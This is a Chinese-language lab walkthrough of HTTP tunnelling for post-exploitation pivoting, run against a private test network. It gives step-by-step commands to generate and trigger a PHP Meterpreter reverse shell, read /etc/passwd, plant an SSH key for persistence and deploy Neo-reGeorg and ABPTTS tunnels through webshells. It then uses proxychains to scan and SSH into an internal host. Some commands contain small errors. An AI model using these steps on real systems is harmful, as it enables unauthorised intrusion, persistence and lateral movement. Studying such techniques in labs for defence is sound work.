# **· HTTP隧道**

> HTTP隧道是一种将其他协议流量封装在HTTP请求/响应中的技术，用于穿透防火墙限制。在后渗透阶段，当目标内网严格限制出站流量（只允许HTTP/HTTPS）时，攻击者可以通过HTTP隧道建立C2通信通道。

![1773104420087](images\1773104420087.png)

---

# **· 环境准备**

`linux`

| 设备   | IP地址                                            | 角色             |
| :----- | :------------------------------------------------ | :--------------- |
| Win11  | 10.0.0.1/24                                       | 物理攻击机       |
| Kali   | 10.0.0.104/24                                     | 攻击机           |
| Ubuntu | 10.0.0.222/24 (ens33) + 192.168.100.10/24 (ens37) | Web服务器/跳板机 |
| Debian | 192.168.100.11/24                                 | 内网目标服务器   |

`Win`

| 设备                | IP地址                                             | 角色             |
| ------------------- | -------------------------------------------------- | ---------------- |
| Win11               | 10.0.0.1/24                                        | 物理攻击机       |
| Kali                | 10.0.0.104/24                                      | 攻击机           |
| Windows-Server-2003 | 10.0.0.101/24 (ens33) + 192.168.100.100/24 (ens37) | Web服务器/跳板机 |
| Windows XP          | 192.168.100.101/24                                 | 内网目标服务器   |

---

# **· 实战流程**

## 1. Linux

`Neo-reGeorg`

### 阶段1：获取Ubuntu初始访问权限

> 攻击机(Kali)操作：

```bash
# 生成PHP后门,上传到Ubuntu的web目录
msfvenom -p php/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f raw > shell.php
```

![image-20260302192926340](images\image-20260302192926340.png)

![image-20260302193708682](images\image-20260302193708682.png)

```bash
# 启动监听
msfconsole -
use exploit/multi/handler
set payload php/meterpreter/reverse_tcp
set LHOST 10.0.0.104
set LPORT 4444
exploit -j
```

![image-20260302194802414](images\image-20260302194802414.png)

```bash
# 触发后门
curl http://10.0.0.222/uploads/shell.php
```

![image-20260302194903177](images\image-20260302194903177.png)

![image-20260302194936845](images\image-20260302194936845.png)

> 获得Meterpreter会话后

```bash
# 查看网络配置
meterpreter > shell
ifconfig
# 确认双网卡：ens33(10.0.0.222) ens37(192.168.100.10)
```

![image-20260302200206376](images\image-20260302200206376.png)

```bash
# 收集内网信息
arp -a
route print
cat /etc/passwd
```

![image-20260302200246518](images\image-20260302200246518.png)

```bash
# 维持访问（添加SSH密钥）
echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQ..." >> ~/.ssh/authorized_keys
```

![image-20260302200802096](images\image-20260302200802096.png)

### 阶段2：部署HTTP隧道

```bash
# 1.将Neo-reGeorg上传至Ubuntu
```



![image-20260302202515246](images\image-20260302202515246.png)

```bash
# 2. 生成加密密钥和隧道脚本
python3 neoreg.py generate -k "jarwayhacknet"    # 自定义密钥
```

![image-20260302203413077](images\image-20260302203413077.png)

```bash
# 3. 将生成的隧道脚本上传到Web目录
cp tunnel.php /var/www/html/
chmod 777 /var/www/html/tunnel.php
```

![image-20260302203659557](images\image-20260302203659557.png)

```bash
# 4. 验证访问
curl http://10.0.0.222/uploads/tunnel.php
# tips:加密后的隧道，乱码是正常的
```

![image-20260302204220902](images\image-20260302204220902.png)

### 阶段3：建立HTTP隧道连接

**攻击机(Kali)操作**：

```bash
# 1. 安装依赖
apt-install python3-requests
```

![image-20260302204622492](images\image-20260302204622492.png)

```bash
# 2. 连接HTTP隧道
python3 neoreg.py -k "jarwayhacknet" -u http://10.0.0.222/tunnel.php -p 1080

# 参数说明：
# -k: 加密密钥（与服务端一致）
# -u: 隧道脚本URL
# -p: 本地socks代理端口
```

![image-20260302205821360](images\image-20260302205821360.png)

```bash
# 连接成功输出
[+] Starting socks server: 127.0.0.1:1080
[+] Established tunnel connection to http://10.0.0.222/uploads/tunnel.php
# tips:
# "Log Level set to [ERROR]" 的含义
#  这个设置完全不影响隧道功能和横向移动,它只是控制控制台输出的信息量
# DEBUG：最详细,显示所有操作
# INFO：显示正常连接信息
# WARNING：只显示警告
# ERROR：只显示错误（当前设置）
```

> 使用隧道可以访问到一个默认演示页面

![image-20260302205927354](images\image-20260302205927354.png)

###  阶段4：配置代理链

```bash
# 编辑proxychains配置文件
vim /etc/proxychains4.conf

# 在末尾添加：
socks5 127.0.0.1 1080

# 注释掉其他代理设置
# 确保使用 dynamic_chain
```

![image-20260302210556259](images\image-20260302210556259.png)

### 阶段5：访问内网Debian

> 测试连通性

```bash
# 通过代理访问内网
proxychains4 nmap -sT -Pn 192.168.100.11 -p 22,80,445
# 80:http,22:ssh端口开放，通过隧道成功扫描
```

![image-20260302210957874](images\image-20260302210957874.png)

> 横向移动至Debian

```bash
#SSH连接
proxychains4 ssh root@192.168.100.11
```

![image-20260302211153725](images\image-20260302211153725.png)

> 成功连接内网Debain

## 2. Windows

### Proxifier + Neo-reGeorg

#### 阶段1：获取Windows-server2003的webshell

```bash
# AntSword连接
```

![image-20260302225833907](images\image-20260302225833907.png)

```bash
# 上传脚本隧道脚本
```

![image-20260302231306478](images\image-20260302231306478.png)

![image-20260302231505898](images\image-20260302231505898.png)

#### 阶段2：配置Proxifier代理工具

> 添加代理服务器

![image-20260302233535824](images\image-20260302233535824.png)

> 设置代理规则

![image-20260302231925680](images\image-20260302231925680.png)

![image-20260302232205552](images\image-20260302232205552.png)

> 检查代理

![image-20260302233716983](images\image-20260302233716983.png)

#### 阶段3：连接隧道

> 执行脚本

```bash
python.exe reGeorgSocksProxy3.py -p 9999 -u http://10.0.0.101:99/tunnel.nosocket.php
```

![image-20260302233809697](images\image-20260302233809697.png)

![image-20260302233830290](images\image-20260302233830290.png)

> 连接内网Web应用测试，隧道建立成功

![image-20260302234550544](images\image-20260302234550544.png)

### Proxifier + ABPTTS

```bash
# 下载必要工具
# impacket工具包
pip install impacket
pip install pycrypto
pip install pyOpenSSL
```

#### 阶段1：获取Webshell

![1772514792584](images\1772514792584.png)

#### 阶段2：ABPTTS隧道搭建

> 生成服务端脚本

```powershell
# 创建配置文件
@"
<configuration>
  <server>
    <!-- 服务器端配置 -->
    <key>WindowsTunnel2024</key>
    <method>AES-256-CBC</method>
    <sleep>100</sleep>
    <useragent>Mozilla/5.0 (Windows NT 5.1; rv:11.0) like Gecko</useragent>
  </server>
  <client>
    <!-- 客户端配置（稍后使用） -->
    <target>http://10.0.0.101/abptts.aspx</target>
    <port>1080</port>
    <threads>10</threads>
    <ssl>false</ssl>
    <timeout>30</timeout>
  </client>
</configuration>
"@ | Out-File -FilePath .\abptts.xml -Encoding UTF8
```

![1772514998023](images\1772514998023.png)

> 生成服务端ASP脚本

```bash
python abpttsfactory.py -o .\Tools\ABPTTS\abptts.asp -k jarwayhacknet
```

> 上传隧道脚本到跳板机

> 启动ABPTTS隧道客户端

```bash
# 创建启动脚本
@"
cd /d C:\Tools\ABPTTS
python abptts.py -c abptts.xml
pause
"@ | Out-File -FilePath .\ABPTTS\start_tunnel.bat

# 在管理员PowerShell中执行
cd C:\Tools\ABPTTS
python abptts.py -c abptts.xml
```

```bash
打开浏览器，访问 http://192.168.100.101
```

